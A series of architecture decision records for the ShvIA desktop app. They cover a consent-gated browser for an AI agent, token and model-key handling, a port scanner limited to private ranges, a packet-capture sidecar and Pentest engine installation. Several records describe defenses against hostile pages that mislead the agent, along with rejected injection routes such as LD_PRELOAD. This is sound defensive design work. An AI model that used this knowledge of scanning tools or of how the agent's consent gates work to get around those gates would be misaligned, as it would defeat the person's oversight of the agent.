- **Ask once at the first start.** A dialog the person has to understand before they have seen anything of the
  app; the notification plus the switch gives the same control later.
- **Install on the first use of the engine instead of at the start.** Spares the download for someone who never opens
  Code mode, but the first use then waits minutes with no feedback; the start does the work while the person is
  still looking at the chat.

---

## ADR-041 — Account discovery asks the shell for aliases too

- **Date:** 06/10/2026 · **Status:** **Accepted** (extends [ADR-033](#adr-033--a-conta-do-claude-code-é-um-id-de-lista-fechada-e-o-diretório-vai-no-filho))

### Context

ADR-033's discovery starts the person's interactive shell and asks which **functions** set a Claude account
variable. That is the shape of the owner's Mac (`~/.zshrc`, measured 09/09/2026). The owner's Linux machines define
the same two commands, `claude-me` and `claude-b3`, as **`alias`** lines in `~/.bashrc`, and the page's
"detect accounts" button found nothing there: on 06/10/2026 the second machine's account selector showed only the
system default, and the owner, reading the module, was told aliases are not read. The module's own comment said so
(*"Shell aliases are **not** read"*) — written about parsing an rc file, and read as if it covered asking the shell.

### Decision

Discovery asks the shell for **aliases as well as functions** — `compgen -a` plus the `alias` builtin in bash (not `BASH_ALIASES`: bash 3.2, the macOS one, lacks it), `aliases` in zsh — and runs
each body through the same narrow parser: a literal assignment, optionally quoted, whose value expands inside `$HOME`
using only `$HOME` or `~`; anything computed is dropped, never guessed. Nothing else changes: the person's rc file is
still **never parsed** (the shell answers), the page still sends an **alias name and never a path**, the answer still
comes from a deliberate gesture (a button, never the boot), and each candidate is confirmed by the person before it is
registered.

### Consequences

- On a machine like the owner's Linux ones, the button now offers both accounts, with the right variable per alias
  (`CLAUDE_CONFIG_DIR` or the credential-profile one).
- An alias and a function with the same name collapse to one candidate (the function first).
- A shell that is neither bash nor zsh still gets the zsh script, as before.

### Not done

The selector still shows only the system default until the person presses the button once; whether the Code panel
should offer that button when it has nothing else is the page's question, not this module's. The seed
(`~/.claude-blue3`, `~/.claude-pessoal`) is not extended to guess `~/.claude-cred-*`: those names are one machine's
convention, and the alias that uses them says so itself.

## ADR-042 — The agent gets a browser of its own on this machine, and every step in it is the person's to allow

- **Date:** 10/10/2026 · **Status:** **Accepted** — the owner's choice of 06/10/2026 on the OpenClaw
  comparison page, item `navegador`: *"logged-in work only on my machine, with consent"*. The
  server half is SHVIA-WEB's (`docs/INFERENCE/NAVEGADOR-LOCAL.md`).
- **Code:** `src-tauri/src/code_bridge/navegador.rs` (the commands, their consent and the window),
  `navegador.js` (the script the window runs), `aparelho.rs` (the dispatcher arm and the status),
  `tray.rs` (the second switch). Measured by `scripts/medir-navegador-local.sh`.

### Context

ADR-039 gave the agent four things from this machine. The thing the OpenClaw page asks for next
is a browser: open a portal that has no API (a carrier's panel, a supplier, an agency), read it,
fill it in. The server can already read a **public** page with a headless Chromium (`fetch_url`); what
it must never hold is a **logged-in session of a person's accounts**. The owner's answer was that
the logged-in part happens here, and the person is asked.

### Decision

**A window of its own, with a profile of its own, and no way back into the app.** `browser.open`
creates a window (`agente-navegador`) the person can see, move and close; closing it ends the agent's access.
The person signs in **by hand**, in that window, so a password never passes through the agent or the
model. Its cookies live in a folder of the app that only the person can read (`navegador-do-agente/`
under the app data folder; a separate WKWebView data store on macOS), not in any other browser's
profile and not in the ShvIA window's.

| command | what the agent gets | asks the person |
|---|---|---|
| `browser.open {url}` | the site, and the title and address if the person allowed that site | **once per site** (until the window closes): a native dialog with the address, the reason as the agent's words, and a warning when the address is on the person's own network |
| `browser.read` | the visible text (20 000 characters), and a numbered list of what can be clicked or typed into (150) | **once per site**, as above; a page the window reached by a redirect is a new site |
| `browser.click {ref}` | the new position of the window | **every time**: the element as the *page* describes it, the site, the reason |
| `browser.type {ref, texto}` | the same | **every time**, quoting the text; never into a field that holds a secret |
| `browser.close` | nothing | no |

**Gates, none of them on the page:**

1. The master switch of ADR-039, **then a second tray switch, "Navegador do agente nesta máquina"**, off by
   default, written only by that menu. With it off the commands answer `desligado` and are not
   listed in `aparelhoStatus().comandos`.
2. A closed list of five names.
3. **Consent in a native dialog**, as above, with no "always allow". The person's grant of a site dies with the
   window; a click or a typed text is never granted ahead.
4. **A secret is never typed.** A field of type `password`, or whose name, id, autocomplete, label or placeholder
   says password, token, OTP, PIN or card, answers `campo_secreto` before anyone is asked. A field the script
   does not recognize that is a `password` input is also refused as not editable text: two rules for the same
   thing (measured: with the first one removed, the second still stops the password and the token slips
   through, which is why the first one exists).

**No channel from the page to Rust.** The window gets no message handler, no `initialization_script`, no
label any capability covers, and Tauri's ACL refuses `invoke` from a remote URL (measured: `app.version` and
`dialog.message` both answered "not allowed" from a page in this window). Every script it runs returns through
`eval_with_callback`, so a hostile page can **lie about what it shows** and cannot call anything. Three rulers in
`navegador.rs` hold this shape: no capability covers the label, no handler is registered, the script is
synchronous and talks to no network.

**What comes back is rebuilt, not forwarded.** `sanear_leitura` writes the answer from the fields it knows,
with caps (text, elements, labels, link targets); a field the page adds is dropped. A link is described by its
host and path, **never its query** (magic links and session ids live there). The value of an input is never
returned, only whether it is filled. Text from a page or from the agent that is quoted in a dialog loses control
characters and the invisible ones that reorder text.

**Which 150 controls, when a page has more (1.46.4).** `totalElementos` is always how many controls were eligible
(visible, enabled, not a hidden input) before the cut. When they all fit, the list is all of them, in document
order, as before. When they do not:

- a page that names its main content (`<main>`, `role="main"`) keeps up to 100 places for the controls inside that
  region, the first ones in document order. The first controls outside it fill the rest, at least 50 when both sides
  have more, so the navigation still shows in part. A side with fewer than its share gives what is left to the
  other. A portal with 180 links in a side menu and a «Baixar fatura» button in its content reads 140 menu links and
  the button;
- a page with no main region, or with every control inside it, keeps the first 150, as before.

The chosen list goes back in document order and is numbered only then (`escolher` in `navegador.js`). The number is
the key `descrever` and `agir` look up for the same reading, so the button the agent names is the button the consent
dialog describes. A new reading still invalidates the numbers of the last one, and a target that changed after the
person was asked is still refused (`mudou`). Every element is either inside the main region or outside it, so nothing
appears twice. The page decides what its `<main>` holds, as it decides everything it shows: this chooses what to
show the agent first, and it is not a boundary.

**The window's own perimeter.** Only `http` and `https` are navigated (`file:`, `shvia:` and `javascript:`
do nothing, also from a link); a pop-up (`window.open`) is refused; a download is refused; the address the agent
opens carries no `user:password@`.

**Why `eval_with_callback`, and what it cost to learn.** The result of a script comes back as JSON, only for a
**synchronous** script (a Promise returns an empty string, measured on WebKitGTK) and an exception is swallowed
on Windows, so the script answers in every path and a ruler forbids `async`, `await` and `Promise` in it.

### Measured (10/10/2026)

`scripts/medir-navegador-local.sh` runs the built app on a virtual display inside a private D-Bus session and a
throwaway HOME, with a fake ShvIA page calling the bridge and a robot that clicks the native dialogs: **39 of 39
checks** on Linux/X11 (WebKitGTK 2.54), including a refused open, a refused click that really did not reach
the portal, a secret field refused, a pop-up and a `file:` link that did nothing, nothing from a hidden field, a
password or a cookie in the answer, and the login cookie surviving an app restart. With the consent in `agir`
removed, or the secret rule removed, the same run fails where it should (a refused click reached the portal; a
token field was typed into).

**Not measured, and said so:** macOS (a data store identifier, macOS 14 or later; older systems share the default
store), Windows (compiled and clippy-clean for `x86_64-pc-windows-gnu`; WebView2 never ran), a Wayland session,
and a real site. A page that checks `isTrusted` on a click will ignore the agent's click.

### Consequences

- A flow with ten clicks asks ten times. That is the price of "with consent"; a per-site "click without asking" is a
  change to make later, in writing, and not a default.
- No screenshot yet: the window is shown to the person, and the agent works from the text and the list of
  elements. A page that is all canvas or image reads empty.
- Content inside an `<iframe>` is not read. A login that needs a pop-up does not work.
- The size of a reading is coupled to the server: the worst page `sanear_leitura` can write (20 000 characters of text and
  150 elements) stays under 110 000 characters, and SHVIA-WEB's answer endpoint takes 128 KB. At the old 64 KB a large page
  came back 422 and the waiting tool waited out its whole ceiling; a test here holds our side of that number. After the
  person answers a dialog, the wait for a page to load is bounded by what is left of the request, so a late answer cannot
  carry the reply past the moment the server stopped waiting.
- The text read goes to the server and into the model: it is untrusted, and the server says so to the model.
  Which model may see it is the server's rule (`FerramentasNoChat`), as for the screen capture.
- The window is not one of the app's windows (1.45.5): `rapida::normais` leaves it out, as it leaves out the quick window
  (ADR-038), so "Sobre" and "Diagnóstico" never write into its page, the tray, the Dock and a second start never bring it
  up in place of ShvIA, and it does not count when the last ShvIA window closes to the tray.

## ADR-043 — The Claude subscription token is made by the desktop and goes to the server without passing the page

- **Date:** 14/10/2026 · **Status:** **Accepted** (extends [ADR-033](#adr-033--a-conta-do-claude-code-é-um-id-de-lista-fechada-e-o-diretório-vai-no-filho): the page names an id from a closed list; and ADR-026: the page proposes values, the native side acts)

### Context

The owner decided on 13–14/10/2026 that Claude Code can run in a Workspace project on the person's own subscription,
with the one-year token `claude setup-token` prints, kept encrypted by ShvIA. The first delivery (SHVIA-WEB 2.114.42)
asked the person to run that command in a terminal and paste its output into Settings → Engines. The desktop is where
the person already has the client installed and signed in, so the owner asked for a button that does both steps
("botão conectar Claude ao Workspace no Desktop").

### Decision

1. **The shell runs `claude setup-token` on a pseudo-terminal it opens**, with the profile's account variable and a lean
   environment, and reads the token off the screen the client draws. Not pipes: the installed client (2.1.300, read and
   not run) renders an Ink screen with a paste prompt, which wants a terminal; the login the shell already drives
   (`claude auth login`) is a different command with a plain prompt.
2. **The token goes from the shell to the server and nowhere else**: `PUT /api/auth/me/claude-subscription` on the
   configured server (HTTPS, or this machine), with the panel's token the page hands over. The page is told phases
   (`aguardando`, `enviando`, `conectado`, `falhou`, `cancelado`), a sign-in URL from Claude's own hosts, a code and a
   message — a closed set of fields built in one place.
3. **A native dialog comes first**, naming the profile and the server; the page cannot answer it (the rule of the login,
   ADR-033's `confirmar_login`).
4. **Ending a flow signals the client's process group by id**, TERM then KILL, at 15 minutes, on cancel and when the app
   quits.

### Alternatives considered

- **Return the token to the page and let the page `PUT` it** (the page already has `authFetch`). Simpler: no HTTP client in
  the shell and no panel token handed to it. Rejected: the secret that opens a subscription would pass through the surface
  a script injected into the server's origin runs in, and the flow would die with the page — a person who goes elsewhere in
  the app while the browser is open would end up not connected.
- **Read the client's stored credentials** (`~/.claude`, the keychain). Not the one-year token (the stored one is the
  short-lived access token that refreshes), and ADR-033's rule stands: credentials are never read, copied or moved here.
- **Replay the client's OAuth flow in the shell.** It would present the shell as the client's OAuth application.
- **Pipes instead of a terminal.** The Ink screen needs raw keyboard input for its paste prompt.

### Consequences

- **No Windows yet.** The capability is `false` there (`recursos.assinatura`) and the paste path in Settings → Engines
  stays. A ConPTY needs a dependency this app does not have; it is a separate decision.
- **The identity that is connected is whichever account the person authorises in the browser.** `setup-token` stores
  nothing on disk, so the profile only decides which configuration and policy the client reads.
- **The client's wording is not a contract.** The reader takes the token between the client's own labels and falls back to
  a run of the right shape; when neither works the flow ends in `sem_token` and the paste path still works. The runbook in
  `docs/code/ASSINATURA-NO-WORKSPACE.md` is the proof that a new client still says it.
- The shell now holds the panel's token for the length of a flow (up to 15 minutes). It is the page's own token, handed to
  the same origin's native side, and the shell keeps it only in the flow.

### Not measured

The sign-in itself: it needs the person's browser. Everything around it is proved on fixtures of the client's screen and on
stand-ins (see the doc's *What was read, and what was NOT run*).

---

## ADR-044 — IPv4 Search runs here, on private ranges only, and the shell is the one that decides

- **Date:** 26/10/2026 · **Status:** **Accepted**

### Context

The owner needed to find which address on a private /22 had port 8006 open, and asked for a tool in the Network module
(`IPv4 Search`, below Pentest) that scans a range and optional ports and reports the result. A scan has to run from the
machine that can reach the range — the server cannot — and a port scanner is a tool whose only difference between the
owner's own network and somebody else's is where it is pointed.

### Decision

1. **The scan runs in the shell and the server never sees it.** The page asks through the bridge
   (`ipv4SearchStart`/`ipv4SearchStop`, `recursos.varreduraIPv4`); results come back as events. The WEB page is a form and a
   report, not an authority.
2. **The shell enforces the limits; the page cannot widen them.** Private ranges only (the WEB's `DestinationPolicy`
   classes), at most a /16, 1,024 ports and 1,000,000 first-pass probes, one scan at a time, and a **native confirmation**
   that shows the normalised range, the ports and the most attempts it can make. A public range is refused, not confirmed.
3. **A TCP connect scan, and nothing more**: one `connect()` per probe, dropped when accepted, no data sent. Raw sockets,
   SYN scans, ICMP and OS-fingerprinting are out — they need privileges this app deliberately never asks for.
4. **Two passes** so an empty /22 does not cost every port on every address; `probeAll` opts out.
5. **The scan belongs to the page that asked.** A new document, a closed window or a quit cancels it.

### Alternatives considered

- **Run it on the server.** It cannot reach the person's private range, and a server that scans on request is the thing
  `DestinationPolicy` exists to prevent.
- **Shell out to `nmap`.** Not installed on most machines, a different command line per OS, and its output is a format to
  parse; the limits above would be the page's promise instead of the shell's code.
- **Allow public ranges behind a stronger confirmation.** A confirmation tells the shell the person clicked, not that the
  range is theirs. The owner's need is a private network; widening it is a separate decision with its own review.

### Consequences

- A host that drops everything is indistinguishable from an empty address: the report says "no answer", not "down".
- Pass 1 can miss a host that drops the common ports and listens only on an odd one; the person can choose `probeAll`.
- There is no server-side audit of scans (unlike Pentest authorizations). The native dialog is the only record, and a log
  of confirmed scans is a possible follow-up.

### Not measured

A scan over a real network with dropping hosts, and the macOS and Windows builds — see `docs/code/IPV4-SEARCH.md`.

## ADR-045 — Packet capture lives in its own program, and the person allows each capture

- **Date:** 27/10/2026 · **Status:** **Accepted**

### Context

The Network module's Traffic tool captures packets on the computer running the Desktop, never on the server. Capturing needs OS
capability the app never has (`CAP_NET_RAW` on Linux, read access to `/dev/bpf*` on macOS, the Npcap driver on Windows), and the
app's process also renders remote web content. The first version (1.31.0) was written without a compiler and without ever
opening a device; building it for real found it did not work — the page could not reach it, the pcapng file it wrote was invalid
and its first packet killed it.

### Decision

1. **A separate program holds the capability** (`traffic-capture`, Wireshark's `dumpcap` split): it is the only code that links
   libpcap, and the only file that is ever granted anything. The app is never elevated.
2. **The sidecar lives as long as its stdin.** Stop closes it (it finishes the file and reports why it stopped); an app that dies
   closes it too, so no privileged capture outlives the app.
3. **Every capture needs a native confirmation** naming the interface and the filter, like the assessment and IPv4 Search do. The
   page's token proves who is asking, not that the person agreed. A refusal rejects `trafficStart` with a code; the page never
   waits on a capture that did not begin.
4. **What is captured stays here.** The file is private, in the app's cache folder, bounded in size, and deleted when the page that
   started the capture is replaced or the app quits; it leaves only through Export, to a path the person chose. The page gets rows,
   not the file.
5. **The grant is for one binary and one group.** On Linux one polkit prompt makes the sidecar `root:<your group>` `0750` with the
   two capabilities, because file capabilities on a world-executable binary would let every local user capture. macOS and
   Windows are not granted by this app: it says what to install (Wireshark's ChmodBPF, Npcap) rather than run privileged commands
   nobody verified.
6. **Linux and macOS bundle it; Windows does not yet.** Building it on Windows needs the Npcap SDK.

### Consequences

- The grant is lost when the package replaces the file; the page shows its permission note again.
- A flood is shown as a sample of rows with the rest counted; the file has everything.
- Real-interface capture, macOS and Windows remain to be run by a person on that hardware.

## ADR-046 — On a Mac the Pentest engine is installed on first use, with consent, instead of shipped inside the signed app

- **Date:** 28/10/2026 · **Status:** **Accepted** (the mechanism is proved on Linux; the Mac that motivated it has not run it yet)

### Context

From 1.32.0 the Pentest engine travelled inside the installer (`externalBin`, beside the executable). On Linux that works, measured
in a real `.deb`. The first Mac to run a signed 1.32.3 (28/10/2026) had the engine in the app and could not start it:
`saiu com erro 255: [PYI-12883:ERROR] Failed to load Python shared library /var/folders/…`. The engine is a PyInstaller one-file
program that unpacks its own libraries into a temp folder at every start, and the build proves, on the build machine, that the
same file starts outside the bundle. The likely cause is library validation under the hardened runtime, which notarization
requires of everything in the bundle: the unpacked libraries are signed ad hoc and carry no Team ID. That is the reading that fits,
not a measurement; the system's own reason came after the path and the About of that build kept 80 characters.

### Decision

1. **A Mac build does not bundle the engine by default** (`scripts/pentest-bundling.mjs`). An engine named explicitly, or
   `SHVIA_BUNDLE_PENTEST_ON_MAC=1`, is bundled and the build then starts it from inside the built `.app` or refuses to finish.
2. **The app installs the pinned copy when the person agrees.** When the engine in use is missing or fails the version check,
   `pentestCompatibility` offers it (`engine.installable`) and `pentestInstallEngine` asks in a native dialog the page cannot
   answer. It downloads into the app's own data folder; no administrator rights, nothing outside that folder.
3. **Everything that is fetched is fixed at build time.** Release, file, SHA-256 and exact size come from `pentest-engine.json`;
   the page names nothing. The download is https to GitHub's hosts only, with redirects followed by hand; it is cut at the pinned
   length, checked against the SHA-256, started with `--fork-version` and moved into place only if it answers the pinned version.
4. **An installed copy is trusted only while it is exactly the pinned file.** It is preferred over a bundled one, re-checked at
   every use, and a rewritten copy loses to the bundled one.

### Alternatives not taken

- **Sign the engine's libraries with the app's identity** (build the engine on the Mac with `--codesign-identity`): the right fix
  for a bundled copy, and it moves the engine's build to a machine this project does not build it on.
- **`com.apple.security.cs.disable-library-validation` for the app:** it weakens library validation for everything the app
  loads, to serve one program that is used occasionally.
- **Install it silently, or at launch:** the person may never use Pentest, and a download that runs a program is theirs to allow.

### Consequences

- The first use of Pentest on a Mac costs a consent and a download of about 90 MB; later uses cost a hash of the file, cached on
  size and modification time.
- The installed copy lives in a folder owned by the person's account, so anything running as them could rewrite it; the re-check
  at every use is what keeps that from running an unpinned file. A race between the check and the start is not closed.
- Raising the pinned engine means raising `bytes` with the SHA-256 (`docs/build.md`), and a Desktop update installs the new copy
  the next time the person agrees.
- Not measured: that a copy launched as a child of the hardened app starts on a real Mac. The install ends by running it, so a
  copy that does not start is never kept, and its cause is shown.

### Update (29/10/2026): the first real click, on a Mac

The consent dialog, the download from GitHub (with its redirect) and the length and SHA-256 check all worked on a real Mac. The
start did not: "did not answer in 20 s", and nothing was kept, as designed. The same file, started in a terminal, took 15.3 s the
first time and 5.3 s the next, mostly waiting on the system, so the 20 s the install shared with the version probe was the
mistake: the install is the first start of a new file, the slowest one. 1.33.4 gives that start 120 s and the macOS probe 60 s,
and ends a timed-out engine's whole process group (SIGTERM, then SIGKILL after 3 s) instead of only the process that was started.
That a start inside the app stays within these deadlines, and why it took longer than 15.3 s there, are not yet measured.


### Update (09/11/2026, 1.40.0): one standing agreement to keep the engine up to date

Every engine pin raise cost the person one consent, because only the exact pinned file counts as installed (seen 02/11: a Desktop
that pinned 1.2.46 read "não instalado" on a Mac that had 1.2.45). The owner approved in principle on 02/11 one standing consent
instead. What was built, and what was refused:

- **Only the install dialog gives it.** The dialog has three buttons: "Instalar e manter atualizado", "Instalar só esta versão" and
  "Cancelar". The first writes `auto-update.json` (`{"enabled": true}`, mode 0600) in the engine's own folder, before the download:
  it is the person's answer, and a failed download does not take it back. Any press that is not one of the two install buttons is
  a refusal.
- **The page can switch it OFF and never ON.** `pentestEngineAutoUpdate({enabled: false})` removes the agreement; `{enabled: true}`
  is refused (`E_PENTEST_AUTOUPDATE_DIALOG_ONLY`), and with no argument it reads. The page already controls the Docker and
  auto-resume rows; a consent the page could give itself would not be a consent.
- **Default is NO**, unlike auto-resume. Nothing is installed unattended until the person pressed the first button once. Only a
  plain file under 1 KiB that says `true` is a yes (not a link, a folder, garbage or a string).
- **What the agreement covers is exactly what the dialog covers.** Once per launch, 20 s after the app is up, with the agreement,
  something pinned for this system and NO engine that runs (a Mac whose pin moved: the old version's folder no longer counts),
  the app downloads the pinned file, checks its length and SHA-256, starts it once and moves it into place: the same function
  the dialog uses, the same pin, the same hosts. A verified pin, or a bundled engine that works, is never replaced.
  A notification says it was updated; a failure other than no connection is notified once and retried at the next launch. An
  offline start is not news and says nothing.
- **Trust is unchanged.** The pin comes from this app, which the person already trusts to update itself; the agreement adds no
  new source, no new host and no new file. It does not widen what an engine may do.
- Not built: a way to switch it on again from the page (it is the dialog, on the next install, or nothing), and a progress bar for
  the 95 MB download. Not measured: the whole path on a Mac across a real Desktop update.

## ADR-047 — The model key of an account grant is asked of the server after consent and handed to one child, never kept

- **Date:** 03/11/2026 · **Status:** **Accepted** (the server half is deployed with its switch off; the page that turns it on is not built, and no real run has used it yet)

### Context

Until 1.35 the key that paid for a Pentest model call was whatever the person had configured on this computer. On 30/10/2026 the
owner chose that it should come from the SHVIA account, where it already exists ("a chave já existe na sessão web"): PT-31. That
reverses a standing rule ("WEB BYOK secrets are never passed to the native process") for one case, and it makes the server's
`model-credential` route the first place in the product that returns a stored provider key in the clear. The rules around it
matter more than the code. Three findings of the read-only investigation of 02/11/2026 shaped them:

- The engine's `persist_current()` copies every environment variable that is an alias of a setting, `LLM_API_KEY` included, into
  `~/.strix/cli-config.json` (measured on the unmodified 1.2.46 engine). A key passed the obvious way would be written to the
  person's disk on every run and would outlive a revoked grant.
- With LiteLLM 1.101.0 a person's own `<PROVIDER>_API_KEY` goes on the wire ahead of a key the engine pinned, for seven of nine
  providers. A key handed over is not a key used unless the person's own connection is removed first.
- A script on the page that can mint a grant could fetch the key unless something else stops it, and ADR-043 already refuses to
  let a secret cross the page.

### Decision

1. **The grant says whose key pays; it never carries the key.** The approved `inference` block gains `credential: "account"`.
   The engine (1.2.47) echoes it at inspection as `credential` and `credentials`, both `"account"`. The app treats any other
   combination as a refusal, so an account grant is never shown as "your local credentials".
2. **The app asks, after the person agrees, over HTTPS, with the grant's bearer as the only credential.** `check` before the
   dialog (nothing handed over), `start` once after the consent, `resume` at every resume. A retest calls no model and asks for
   nothing. The request names a purpose and, for a resume, the run: never a user, a server or a model. The answer must name the
   provider and model the engine approved and is read with unknown fields refused.
3. **The key goes to one child through one variable the app names**, `STRIX_RUN_LLM_API_KEY`, which is not an alias of any
   setting and so is never persisted. The server cannot name a variable. The person's own model connection (the engine's aliases
   for it, and the key and base variables LiteLLM reads for each provider an account key can pay for) is removed from that child,
   as a closed list: the engine reads web-search, Postman and dedupe-model settings from the same environment and they must keep
   working. Every other use of the engine has the variable removed.
4. **Memory only.** The key lives in a wiping buffer from the socket to the one `Command::env` call and is dropped right after
   the spawn. Its type cannot be printed, cloned or serialized, and no struct that is written to disk has a field for it. A
   test spawns through the real recording path and searches every file it wrote.
5. **No fallback.** Every refusal, timeout or malformed answer for an account grant ends the start. The engine would refuse to run
   an account grant without its key anyway.
6. **The page never sees the key.** The page still passes only the grant's token; no bridge method returns the key. What the
   page's own script can do with the bearer is not closed by this (owner decision of 02/11/2026: accept and document); the
   server refuses browser callers, hands `start` over once, caps resumes and audits each call, which narrows it.

### Alternatives not taken

- **`LLM_API_KEY` and `STRIX_LLM` in the child's environment, no engine change.** It writes the key to disk (finding 1).
- **`--config <file>` holding the key.** A disk write by definition.
- **Let the server name the variables, or send a ready environment.** Arbitrary environment injection into the child: whoever
  holds a valid certificate could set `LD_PRELOAD` or `PATH`.
- **Put the key in the `verify` envelope.** The engine would carry it through hundreds of verifications and the history path.
- **Let the page fetch the key and pass it to `startPentest`.** Exactly what ADR-043 rejected.
- **An inherited pipe instead of the environment.** Strictly better against other processes of the same user, still child-only
  and no disk. The owner chose the environment; the engine reads it in one function, so a later switch is local.
- **The inference gateway (PT-21), where the key never leaves the server.** Still the better long-term target, and a separate,
  paid, unmeasured phase.

### Consequences

- A failure between the server handing over a `start` and the spawn costs the person the grant (one shot): the page asks for a
  new evaluation. It keeps a stolen bearer from fetching later.
- Removing the key from the account does not stop a running engine; revoking the grant does (the engine verifies it before every
  model call). A resume picks up the key as it is in the account then, so a fixed key is picked up by pressing Resume.
- During a run the key is in the environment of the engine and of its one-file launcher: not on disk, readable by processes of the
  same user. Wiping is best effort; the HTTP client, the TLS stack and `Command` keep copies.
- Needs Desktop 1.36.0 and engine 1.2.47; an older pair keeps running on local configuration, unchanged.
- Not measured: a real run, with a real provider, a real server and a real Mac. The parts are proved separately (the engine's own
  tests, the server's tests, this app's parser and spawn tests against a fake server).

## ADR-048 — Agent text reaches the Pentest page, masked, from local files only, and this app keeps no copy

**Context.** The owner asked on 29/10 and 30/10/2026 to see what an assessment is doing from the SHVIA page, and approved sending
the engine's log to the server (PT-32). Reading the code showed that `runtime.log` does not hold it (in `-n` mode the engine prints a
startup panel, one panel per vulnerability and tracebacks) and that what the agents say and run is in the transcript the separate
viewer reads, unmasked. Until now the page received only the engine's sanitized metadata (tests, model use, incidents).

**Decision.**

1. **The text goes from the engine's files to the page and nowhere else.** `pentestActivity` runs the engine's read-only
   `activity` command against the run this window owns and returns a validated window. The server gets no copy, so the Pentest
   consent text and the retention rule do not change; the run folder's own retention is the only one. (The earlier design,
   storing masked lines on the server, was not taken: it is a new data flow that can carry the target's data, and the owner's
   question never needed another device.)
2. **The engine masks, this app validates.** The engine masks the usual credentials before it clips; this app refuses, as a
   whole, an answer that is not exactly the contract (kinds, sizes, control characters, cursor). It adds no second masking pass,
   because a pattern it would add is one the engine already has and the two would drift.
3. **The page is trusted with the text as it is with the rest of the local run.** It is the configured server's page (the
   authority is checked against the run's), and it receives agent text that may carry what a target returned. **Nothing in this
   app stops a page from sending that text on**; the shipped script does not (a face test fails if it sends anything), and the
   section tells the person not to share the screen. This is the same trust ADR-047 accepted for the grant's bearer, now
   for text instead of a key.

**Consequences.** Needs Desktop 1.37.0 and engine 1.2.49; an older pair shows "Update the Desktop" or the Desktop's sentence and
nothing else changes. Masking is best effort and its limit is said on the page. Not measured: a real run's rows on the owner's Mac.


## ADR-049 — The PDF report is rendered by the engine and saved by the Desktop, and the page only learns whether it was saved

**Context.** On 12/11/2026 the owner asked that the result PDF not require the site to be downloaded and be available from the
Desktop. Until then a person reached a PDF through the native viewer (a browser page with a session of its own, whose "Export
report" button the engine serves) or through the server (the report content uploaded under a separate consent, rendered there,
downloaded from a signed-in page). Both leave the app.

**Decision.**

1. **The engine renders, the Desktop saves.** `savePentestReport` runs the engine's new `report-pdf` command (fork 1.2.55) against the
   run this window owns, into a scratch file in the run's own private directory, and opens the native "Save as" dialog. The viewer is
   not started and the server is not called, so the report-sharing consent and the retention rule do not change.
2. **The page gets a verdict, never the bytes, a path or a name.** It resolves `{saved}` and cannot choose the run or the file, as
   with `openPentestViewer`. The PDF is not handed to the page to be saved by it, because the page would then hold the whole report
   and could send it on; here only the person's own save leaves the engine's output.
3. **The button waits for an engine that has the command.** `pentestStatus().canSavePdf` is true only for a run on disk and a pin of
   1.2.55 or later, read from `pentest-engine.json` and not from a probe, so an older pin never shows a button that can only fail.
4. **The PDF is the viewer's, in English.** It is not the server's `report-pdf-v1` document, which is built from the exported report
   package and translated to pt-BR there. Two PDFs of one product is a gap this decision does not close; closing it means the engine
   rendering the server's document from the same package, a change to the engine's contract with the server.

**Consequences.** Needs Desktop 1.42.0 and engine 1.2.55; until the pin moves the page does not offer the button. Not measured: the
dialog and the engine's first start on a Mac.


### Pentest desktop account proof

The Web mints a narrow, short-lived proof for the account that rendered the Pentest
page. The native bridge verifies it on the configured server and keeps it in memory
for the current document. A start grant must belong to the same account. Native
recovery stores the account and origin, and older descriptors without an account
remain on disk without being adopted. An already authorized background retry is
tied to the exact saved run and controller. Navigation closes the local viewer.

---

## ADR-050 — Consolidate the Desktop and Mobile repositories

**Status** — Proposed on November 19, 2026. Owner review planned for November 20,
2026. Implementation awaits that review.

### Proposal

Use the existing public `shvia-desktop` repository for both Tauri clients. Keep
Desktop at the root to preserve its build and publishing paths. Import
`shvia-mobile` under `apps/mobile/` with its own Rust and npm manifests, lockfiles,
version, changelog, CI, and releases. A shared repository lets one pull request
review and test a change to both shells. The private `shvia-web` repository
continues to serve the product interface that both apps already load.
[Desktop build and publication](build.md#distribuição) ·
[Mobile operations](https://github.com/samirhvbr/shvia-mobile/blob/fa05b3e80725e50cc434958713c5e18c3cef6387/docs/operations.md) ·
[Web and native client integration](https://github.com/samirhvbr/shvia-mobile/blob/fa05b3e80725e50cc434958713c5e18c3cef6387/docs/integration.md)

### Duplication observed

- At Desktop `cc45ee3` and Mobile `fa05b3e`, 72 tracked file paths matched and
  28 of those files were byte-identical. Examples include the brand mark and the
  Vite and TypeScript configuration. The Desktop splash was ported from Mobile.
  Both stylesheets call for parity, but their fallback backgrounds now differ
  (`#111317` on Desktop and `#0B0F17` on Mobile). Review that difference before
  sharing visual tokens.
  [Desktop styles](https://github.com/samirhvbr/shvia-desktop/blob/cc45ee357da92df48e81658bee063b31d63ac678/src/styles.css) ·
  [Mobile styles](https://github.com/samirhvbr/shvia-mobile/blob/fa05b3e80725e50cc434958713c5e18c3cef6387/src/styles.css)
- Both Rust shells repeat the server host list and inject an offline banner
  that confirms loss of connectivity by probing `/up`. Those are candidates
  for a small follow-up once both builds pass. Keep platform-specific
  navigation rules and presentation with their respective apps.
  [Desktop shell](https://github.com/samirhvbr/shvia-desktop/blob/cc45ee357da92df48e81658bee063b31d63ac678/src-tauri/src/lib.rs#L54) ·
  [Mobile shell](https://github.com/samirhvbr/shvia-mobile/blob/fa05b3e80725e50cc434958713c5e18c3cef6387/src-tauri/src/lib.rs#L270)
- The served page calls `window.__shviaCode.saveFile` with `name` and
  `dataBase64` when available. Desktop implements it through its native Code
  bridge. Mobile exposes it through its own save command. Test the contract
  across both shells while keeping native permissions, iOS push and biometrics,
  Desktop process execution, and the Desktop updater with their respective apps.
  [Desktop save bridge](https://github.com/samirhvbr/shvia-desktop/blob/cc45ee357da92df48e81658bee063b31d63ac678/src-tauri/src/code_bridge/shim.rs#L192) ·
  [Mobile save bridge](https://github.com/samirhvbr/shvia-mobile/blob/fa05b3e80725e50cc434958713c5e18c3cef6387/src-tauri/src/lib.rs#L145)

### Costs and rollout

Keeping both repositories separate avoids a migration and leaves parity fixes
to coordinated pull requests. Bringing the private Web server into the same
repository would require a change in who can see the code or contribute to the
public clients. The proposed scope takes on the cost of moving one app's
source and CI while preserving both delivery paths.

1. Record the source SHAs, branches, tags, release assets, issues, PRs,
   workflows, settings, and distribution endpoints. Import Mobile on a review
   branch with its commit ancestry intact. Compare the imported tree against
   the recorded source.
2. Route CI and release workflows by app. Scope the working directories,
   caches, version checks, and permissions. There are 22 overlapping tag names
   in the audited tag sets. Preserve historical tags and assets at their
   existing URLs. Keep new Desktop tags numeric and use `mobile-vX.Y.Z` for new
   Mobile releases so the repository-wide `Latest` badge can continue to point
   to Desktop.
3. Validate the existing checks per platform. Test login, offline handling,
